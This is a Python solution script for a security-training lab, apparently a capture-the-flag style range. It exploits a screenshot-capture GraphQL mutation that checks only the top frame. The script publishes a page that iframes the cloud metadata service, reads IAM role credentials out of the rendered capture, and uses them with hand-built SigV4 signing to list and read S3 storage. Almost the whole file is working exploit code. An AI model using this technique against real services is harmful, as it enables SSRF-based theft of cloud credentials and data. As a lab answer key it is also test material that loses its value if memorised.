#!/usr/bin/env python3
"""GQL-VH-02 solution: captureScreenshot checks only the top frame, so a public page frames the metadata service.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password ...

Steps: publish a page on the dashboard's exploit server that frames the metadata service's role list, capture it,
wait out the one-capture-a-minute limit, capture a page that frames the role's credentials, then sign S3 requests
with them (SigV4) and read the newest render assets object from storage. The top-level check refuses
http://169.254.169.254/ itself, so the page you capture must be a public one. Takes a little over a minute. Exit 0
once the dashboard shows the lab solved; 2 when the range refuses a step (the patched build). Standard library only.
"""
from __future__ import annotations

import argparse
import datetime
import hashlib
import hmac
import html
import http.cookiejar
import json
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "gql-vh-02-frame-credentials"
EXPLOIT = "http://exploit.oast.test"          # the dashboard's exploit server, as the range's services see it
METADATA = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
REGION = "eu-west-2"
CSRF = re.compile(r'<meta\s+name="csrf-token"\s+content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"')
CAPTURE = "mutation($url: String!) { captureScreenshot(url: $url, width: 1280) { id url title text } }"
PAGE = ("<!doctype html><html><head><title>Partner status board</title></head><body style='font-family:sans-serif'>"
        "<h1>Partner status board</h1><iframe src='{src}' style='width:1200px;height:600px;border:0'></iframe>"
        "</body></html>")


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Site:
    """One origin with its own cookies; no proxy, no automatic redirects."""

    def __init__(self, base: str, headers: dict | None = None):
        self.base = base.rstrip("/")
        self.headers = dict(headers or {})
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect(),
                                                  urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def request(self, method: str, path: str, form: dict | None = None, body=None, data: bytes | None = None,
                headers: dict | None = None) -> tuple[int, dict, bytes]:
        hdrs = dict(self.headers, **(headers or {}))
        if form is not None:
            data = urllib.parse.urlencode(form).encode()
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
        elif body is not None:
            data = json.dumps(body).encode()
            hdrs["Content-Type"] = "application/json"
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=120) as resp:
                return resp.status, dict(resp.headers), resp.read()
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers), exc.read()

    def text(self, method: str, path: str, **kw) -> tuple[int, str]:
        status, _headers, raw = self.request(method, path, **kw)
        return status, raw.decode("utf-8", "replace")

    def json(self, method: str, path: str, **kw) -> tuple[int, dict]:
        status, _headers, raw = self.request(method, path, **kw)
        try:
            data = json.loads(raw)
        except ValueError:
            data = {}
        return status, data if isinstance(data, dict) else {"items": data}

    def csrf(self, path: str) -> str:
        _status, page = self.text("GET", path)
        m = CSRF.search(page)
        if not m:
            raise SystemExit(f"no form token on {path}")
        return html.unescape(m.group(1) or m.group(2))


def sign_in(app: Site, user: str, password: str) -> None:
    status, _h, _b = app.request("POST", "/login", form={"username": user, "password": password,
                                                          "csrf_token": app.csrf("/login")})
    if status not in (302, 303):
        raise SystemExit(f"sign-in as {user} failed (HTTP {status})")


def api_key(app: Site, name: str) -> str:
    """Create an API key on Settings → API keys (at the 10-key limit, revoke the old ones first)."""
    for _attempt in range(2):
        token = app.csrf("/settings/api-keys")
        status, headers, raw = app.request("POST", "/settings/api-keys", form={"name": name, "csrf_token": token})
        page = raw.decode("utf-8", "replace")
        if status in (302, 303):
            _s, page = app.text("GET", urllib.parse.urlsplit(headers.get("Location", "/settings/api-keys")).path)
        m = re.search(r'id="new-key">([^<]+)<', page)
        if m:
            return html.unescape(m.group(1)).strip()
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', page):
            app.request("POST", f"/settings/api-keys/{key_id}/revoke", form={"csrf_token": token})
    raise SystemExit("no API key was shown")


def publish(academy: Site, body: str) -> str:
    """A page on the dashboard's exploit server; returns its address as the range sees it."""
    path = f"/status-{secrets.token_hex(4)}.html"
    status, _h, _b = academy.request("POST", "/exploit/files", form={
        "path": path, "status": "200", "headers": "Content-Type: text/html; charset=utf-8", "body": body,
        "csrf_token": academy.csrf("/exploit")})
    if status not in (200, 302, 303):
        raise SystemExit(f"the exploit server did not take the page (HTTP {status})")
    return EXPLOIT + path


def wait_solved(academy: Site, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, state = academy.json("GET", f"/labs/{LAB}/status")
        if status == 200 and state.get("solved"):
            return True
        time.sleep(0.5)
    return False


def capture(api: Site, url: str, new_key, patience: float = 90) -> tuple[dict | None, str]:
    """captureScreenshot(url:), waiting out the one-capture-a-minute limit (and making a new API key if the old one
    was revoked meanwhile). (capture, error)"""
    deadline = time.time() + patience
    while True:
        status, out = api.json("POST", "/graphql", body={"query": CAPTURE, "variables": {"url": url}})
        error = "; ".join(e.get("message", "") for e in out.get("errors") or [])
        if not error and isinstance(out.get("error"), dict):
            error = out["error"].get("message", "")
        if status == 401 and time.time() < deadline:
            api.headers["Authorization"] = f"Bearer {new_key()}"
            continue
        if "a minute" in error and time.time() < deadline:
            time.sleep(10)
            continue
        return (out.get("data") or {}).get("captureScreenshot"), error


def sigv4(method: str, url: str, creds: dict) -> dict:
    """AWS Signature Version 4 headers for an S3 request (empty payload) with temporary credentials."""
    parts = urllib.parse.urlsplit(url)
    now = datetime.datetime.now(datetime.timezone.utc)
    amz_date, day = now.strftime("%Y%m%dT%H%M%SZ"), now.strftime("%Y%m%d")
    payload = hashlib.sha256(b"").hexdigest()
    headers = {"host": parts.netloc, "x-amz-content-sha256": payload, "x-amz-date": amz_date,
               "x-amz-security-token": creds["Token"]}
    query = "&".join(f"{urllib.parse.quote(k, safe='-_.~')}={urllib.parse.quote(v, safe='-_.~')}"
                     for k, v in sorted(urllib.parse.parse_qsl(parts.query, keep_blank_values=True)))
    signed = ";".join(sorted(headers))
    canonical = "\n".join([method, parts.path or "/", query, "".join(f"{k}:{headers[k]}\n" for k in sorted(headers)),
                           signed, payload])
    scope = f"{day}/{REGION}/s3/aws4_request"
    to_sign = "\n".join(["AWS4-HMAC-SHA256", amz_date, scope, hashlib.sha256(canonical.encode()).hexdigest()])
    key = ("AWS4" + creds["SecretAccessKey"]).encode()
    for part in (day, REGION, "s3", "aws4_request"):
        key = hmac.new(key, part.encode(), hashlib.sha256).digest()
    signature = hmac.new(key, to_sign.encode(), hashlib.sha256).hexdigest()
    out = {k: v for k, v in headers.items() if k != "host"}
    out["Authorization"] = (f"AWS4-HMAC-SHA256 Credential={creds['AccessKeyId']}/{scope}, SignedHeaders={signed}, "
                            f"Signature={signature}")
    return out


def s3(site: Site, creds: dict, path: str) -> tuple[int, str]:
    return site.text("GET", path, headers=sigv4("GET", site.base + path, creds))


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()
    app, academy = Site(args.app), Site(args.academy)
    sign_in(app, args.user, args.password)
    api = Site(args.app, {"Authorization": f"Bearer {api_key(app, 'page captures')}", "Accept": "application/json"})
    print("1. Signed in as", args.user, "and created an API key")

    page = publish(academy, PAGE.format(src=METADATA))
    def new_key() -> str:
        return api_key(app, "page captures")

    shot, error = capture(api, page, new_key)
    print(f"2. captureScreenshot({page}) with a frame of {METADATA}:", error or "captured")
    if not shot:
        print("   refused: the patched build sends every request of the browser, frames included, through the policy")
        return 2
    roles = [line.strip() for line in (shot.get("text") or "").splitlines()
             if line.strip() and line.strip() != "Partner status board"]
    if not roles:
        print("   the frame showed nothing")
        return 2
    role = roles[0]
    print("   the frame shows the instance's role:", role)

    print("3. Waiting for the next capture (one a minute per account) ...")
    shot, error = capture(api, publish(academy, PAGE.format(src=METADATA + role)), new_key)
    text = html.unescape((shot or {}).get("text") or "")
    m = re.search(r'\{[^{}]*"AccessKeyId"[^{}]*\}', text)
    if not m:
        print("   no credentials in the capture:", error or text[:200])
        return 2
    creds = json.loads(m.group(0))
    print(f"   the capture's text holds the role's credentials: {creds['AccessKeyId']} (expires {creds['Expiration']})")

    storage = Site(args.app)
    status, listing = s3(storage, creds, "/storage/")
    buckets = re.findall(r"<Name>([^<]+)</Name>", listing)
    print(f"4. ListBuckets with them -> HTTP {status}: {', '.join(buckets) or listing[:200]}")
    if not buckets:
        return 2
    bucket = buckets[0]
    status, objects = s3(storage, creds, f"/storage/{bucket}?list-type=2")
    items = re.findall(r"<Key>([^<]+)</Key>.*?<LastModified>([^<]+)</LastModified>", objects, re.S)
    if status != 200 or not items:
        print(f"   listing {bucket} -> HTTP {status}")
        return 2
    newest = max(items, key=lambda kv: kv[1])[0]
    status, body = s3(storage, creds, f"/storage/{bucket}/{urllib.parse.quote(html.unescape(newest))}")
    print(f"5. GET {bucket}/{newest} -> HTTP {status}: {body[:120].strip()!r}")
    if status != 200:
        return 2
    solved = wait_solved(academy)
    print("6. The dashboard shows the lab", "solved" if solved else "not solved yet")
    return 0 if solved else 1


if __name__ == "__main__":
    sys.exit(main())
